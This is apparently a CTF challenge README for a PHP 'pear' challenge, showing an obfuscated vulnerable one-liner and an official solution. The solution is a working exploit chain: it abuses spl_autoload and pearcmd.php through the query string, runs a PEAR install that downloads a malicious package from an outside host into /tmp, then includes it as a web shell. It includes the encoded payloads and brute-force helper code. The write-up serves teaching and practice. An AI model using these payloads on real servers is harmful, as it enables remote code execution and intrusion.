### Summary
RCE with PEAR (and with some unnecessary obstacles like is_numeric) 

### Info
[Source code](../tree/master/2019/php/pear/)

```
<?=!@(is_numeric($_=$_GET["🍐"])&&(list($Ο,$О)=explode('e',$_))&&("xPeRAxxeeeJJ"^$Ο)(pack("C*",...str_split($О,3)))||highlight_file(__FILE__));
```

Solved: 0 / 32

* You can enter a numerical string and hope that the string before 'e' xor that weird string could produce a useful function
* Then you hope the string after 'e' is a useful argument

### Description
The question is originally like this:
```
<?='';@($_=$_GET["🍐"])?@include($_.".php"):highlight_file(__FILE__);
```
The objective is much clear: LFI to RCE. But greedy people always take unnecessary actions to make things complicated. The additional part is unnecessary because it does not reflect practical use cases or involve gadget chains. With those additional challenges on is_numeric, homoglyph, function name guessing and payload encoding, it defeats the purpose of the question. CTF challenges should be modularized enough so that beginners can also enjoy but not be enjoyed.

### Official Solution
<details><summary>Spoiler alert</summary>

Download the malicious PEAR package to `/tmp` 
```
?+install+--installroot+/tmp+http://ozetta.net/malware-1.0.0.tar.gz?&🍐=%0b%20%09%0d%20%0d%0c%0a%09%0a%2b%2e0e112101097114099109100
```

Include the downloaded php file
```
?🍐=%0b%20%09%0d%20%0d%0c%0a%09%0a%2b%2e0e047116109112047117115114047108111099097108047108105098047112104112047109097108119097114101047048&0=/checksec.sh
```


* Check what function you could use first...
```
foreach(get_defined_functions()["internal"] as $v){
    $b = $v ^ "xPeRAxxeeeJJ";
    if(is_numeric($b)){
        echo $v."\t".urlencode($b)."\n";
    }
}
```
* Nothing! Maybe change some lower cases to upper cases? It turns out that you need to pad a number...
```
foreach(get_defined_functions()["internal"] as $v){
    $b = ($v ^ "xPeRAxxeeeJJ") . "0";
    if(is_numeric($b)){
        echo $v."\t".urlencode($b)."\n";
    }
}
```
* So you get `spl_autoload` with `%0B+%09%0D+%0D%0C%0A%09%0A%2B.0`... Whatever.
* Load which class? By default, the `php:7-apache` Docker image has PEAR (the fruit is a hint?), so you can load the file `pearcmd.php`.
  * Check the writeup for exploiting pearcmd [here](https://khack40.info/camp-ctf-2015-trolol-web-write-up/) if you need more detailed steps
* `112101097114099109100` = `pearcmd`
* That's why `🍐=%0b%20%09%0d%20%0d%0c%0a%09%0a%2b%2e0e112101097114099109100`
* pearcmd accepts argv. In fact, the query string will be treated as argv (sounds like CVE-2012-1823). For example:
```
?+info+&🍐=%0b%20%09%0d%20%0d%0c%0a%09%0a%2b%2e0e112101097114099109100
```
* Then you should create a fake package and upload to your server. 
* And then use the `install` command with `--installroot` option on `/tmp`. To get rid of those craps after 🍐, add a ? to make the craps look like a query string.
* The webshell will be downloaded to `/tmp/usr/local/lib/php/malware/0.php` where `malware/0.php` depends on your package. Now you can load "/tmp/usr/local/lib/php/malware/0" instead of "pearcmd".
* `047116109112047117115114047108111099097108047108105098047112104112047109097108119097114101047048` = `/tmp/usr/local/lib/php/malware/0`
* Finally enjoy your web shell...

</details>

### Write-ups
No One Plays